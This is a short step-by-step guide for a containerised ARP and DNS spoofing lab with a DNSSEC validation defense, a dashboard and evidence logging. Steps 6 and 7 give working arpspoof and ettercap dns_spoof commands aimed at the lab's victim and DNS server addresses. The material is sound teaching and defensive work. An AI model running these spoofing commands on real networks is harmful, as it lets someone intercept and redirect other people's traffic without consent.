# GUIDE (60 minute plan) — see chat answer for the same steps

0. Install Docker (Windows: Docker Desktop + WSL2 | Ubuntu: sudo apt install docker.io docker-compose-v2)
1. unzip arp-dns-project.zip && cd arp-dns-project
2. docker compose up -d --build         (first build 5-10 min)
3. docker compose ps                    (5 containers Up)
4. Browser: http://localhost:8501
5. Baseline: docker exec -it victim bash -c "python3 /app/defense/dnssec_validate.py secure.lab.local 10.9.0.11"   -> VALID
6. ARP attack:  docker exec -it attacker arpspoof -i eth0 -t 10.9.0.5 10.9.0.11
7. DNS attack:  docker exec -it attacker ettercap -T -q -i eth0 -P dns_spoof -M arp:remote /10.9.0.5// /10.9.0.11//
   victim:      dig @10.9.0.11 secure.lab.local      (spoofed 10.9.0.105 without DNSSEC)
                python3 /app/defense/dnssec_validate.py secure.lab.local 10.9.0.11   -> FAILED
8. Dashboard -> "Auto-Heal now"   (or AUTO_HEAL=1 docker compose up -d victim)
9. Evidence: logs/alerts.jsonl, logs/alerts.csv, logs/attack.pcap (Wireshark)
10. Cleanup: docker compose down
